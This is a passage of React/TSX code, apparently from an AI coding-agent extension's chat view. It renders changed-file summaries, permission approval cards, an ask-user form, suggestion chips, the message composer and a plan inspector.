                          compactActions={allowPinnedChanges}
                        />
                      ) : (
                        <FilesChangedSummaryCard
                          fileCount={changeFileEntries.length}
                          totals={liveTotals}
                          onExpand={() => setChangesExpanded(true)}
                          onUndo={handleUndoAgentChanges}
                          undoDisabled={!canUndoAgentChange}
                        />
                      )}
                    </div>
                  )}
                  {showHistoricalPanel && (
                    <div className="completed-changes-inline">
                      {historicalExpanded ? (
                        <CompletedChangesPanel
                          entries={archivedChangeEntries}
                          totals={historicalTotals}
                          onAction={handleDiffPreviewAction}
                          onUndo={undefined}
                          undoDisabled
                          onCollapse={() => setHistoricalExpanded(false)}
                          defaultExpanded
                          compactActions={false}
                        />
                      ) : (
                        <FilesChangedSummaryCard
                          fileCount={archivedChangeEntries.length}
                          totals={historicalTotals}
                          onExpand={() => setHistoricalExpanded(true)}
                          onUndo={() => undefined}
                          undoDisabled
                          showUndo={false}
                        />
                      )}
                    </div>
                  )}
                </div>
                <div className="chat-input-container">
                  {showPinnedWidgets && (
                    <div className="pinned-widgets">
                      {showPinnedTasks && taskStats && (
                        <TaskSummaryCard stats={taskStats} onExpand={() => setTaskPanelExpanded(true)} />
                      )}
                    </div>
                  )}
                  {approvalQueue.length > 0 && (
                    <div
                      className="approval-queue-container"
                      role="region"
                      aria-label={`${approvalQueue.length} pending approval${approvalQueue.length === 1 ? "" : "s"}`}
                    >
                      {approvalQueue.length > 1 && (
                        <div className="approval-queue-count">
                          {approvalQueue.length - 1} more pending after this
                        </div>
                      )}
                      <PermissionCard
                        key={approvalQueue[0].id}
                        payload={approvalQueue[0]}
                        onChoice={handleApprovalChoice}
                        // Someone typing in the composer keeps the focus:
                        // the card's 1-4 shortcuts must not catch the
                        // next keystroke of a message.
                        autoFocus={!composerHasFocus()}
                      />
                    </div>
                  )}
                  {askUserRequest && (
                    <AskUserForm
                      key={askUserRequest.id}
                      id={askUserRequest.id}
                      questions={askUserRequest.questions}
                      onSubmit={handleAskUserSubmit}
                    />
                  )}
                  <BackgroundTaskTile
                    tasks={backgroundTasks}
                    expanded={backgroundPanelOpen}
                    onToggleExpanded={toggleBackgroundPanel}
                    onCancel={cancelBackgroundTask}
                    onDismiss={dismissBackgroundTask}
                  />
                  {/* The composer stays up while a permission or question
                      card is open: a message typed there queues behind the
                      turn without answering the card (the card keeps its
                      own "Tell Bandit what to do instead" notes field for
                      a denial reason). */}
                  {/* Next-prompt prediction: clickable chips that FILL the
                      composer (never auto-send). Hidden while streaming and
                      when a permission/ask card is up. */}
                  {suggestions.length > 0 && !isChatStreaming && approvalQueue.length === 0 && !askUserRequest && (
                    <div className="suggestion-chips" role="list" aria-label="Suggested next prompts">
                      {suggestions.map((s, i) => (
                        <button
                          key={`${i}-${s}`}
                          type="button"
                          className="suggestion-chip"
                          role="listitem"
                          title="Fill the composer with this"
                          onClick={() => { setComposerValue(s); setSuggestions([]); }}
                        >
                          {s}
                        </button>
                      ))}
                    </div>
                  )}
                  <Composer
                    composerValue={composerValue}
                    setComposerValue={setComposerValue}
                    composerDisabled={composerDisabled}
                    isChatStreaming={isChatStreaming}
                    onSubmit={handleSendPrompt}
                    onCancel={handleCancelResponse}
                    contextFiles={contextFiles}
                    onAttachContext={handleAttachContext}
                    onRemoveContextFile={handleRemoveContextFile}
                    images={imageAttachments}
                    onPasteImages={handlePasteImages}
                    onRemoveImage={handleRemoveImageAttachment}
                    autoContextEnabled={autoContextEnabled}
                    onToggleAutoContext={handleToggleAutoContext}
                    queuedPrompts={promptQueue.items}
                    onCancelQueuedPrompt={promptQueue.remove}
                    onEditQueuedPrompt={promptQueue.edit}
                    slashCommands={EXTENSION_SLASH_COMMANDS}
                    mentionSuggestions={mentionSuggestions}
                    onFileMentionQuery={handleFileMentionQuery}
                    onRequestSkills={handleRequestSkills}
                    voiceMicEnabled={voiceMicEnabled}
                    onMicStart={handleMicStart}
                    onMicStop={handleMicStop}
                    micState={micRecording}
                    autoApproveEdits={autoApproveEdits}
                    onToggleEditAutoApprove={handleToggleAutoApproveEdits}
                    permissionMode={permissionMode}
                    onCyclePermissionMode={handleCyclePermissionMode}
                    modelLabel={modelLabel}
                    providerKind={providerKind}
                    onSelectProvider={handleSelectProvider}
                    onEditModel={handleEditModel}
                    onEditOllamaUrl={handleEditOllamaUrl}
                  />
                </div>
              </section>
            )
          )}
          {showPlanPanel && (
            <section
              id="stealth-plan-panel"
              className="stealth-inspector"
              role={planTabsVisible ? "tabpanel" : undefined}
              aria-hidden={!showPlanPanel}
            >
              {inspectorEmpty ? (
                <div className="agent-ui-panel agent-ui-empty-state">
                  <p>No plan details yet. Start a run to populate this section.</p>
                </div>
              ) : (
                <>
                  <PlanTree
                    events={events}
                    plan={inspectorPlan ?? undefined}
                    selectedStepId={selectedStepId}
                    onSelectStep={(step) => setSelectedStepId(step.id)}
                  />
                  <PlanActivity events={events} showEmptyState={false} />
                  <PlanEvaluationCard run={inspectorRunForEvaluation} />
                  <TelemetryPanel telemetry={telemetry} />
                  <AgentConsole events={events} />
                </>
              )}
            </section>
          )}
        </div>
      )}

      <OverlayLayer
        toast={toast}
        cancelToastDismiss={cancelToastDismiss}
        scheduleToastDismiss={scheduleToastDismiss}
        dismissToast={dismissToast}
        rateLimitToast={rateLimitToast}
        onViewUsageFromToast={handleViewUsageFromToast}
        onDismissRateLimitToast={handleDismissRateLimitToast}
        usageModalOpen={usageModalOpen}
        usageSnapshot={usageSnapshot}
        usageStatus={usageStatus}
        usageError={usageError}
        onCloseUsageModal={handleCloseUsage}
        onRefreshUsage={handleRefreshUsage}
      />
    </div>
  );
}

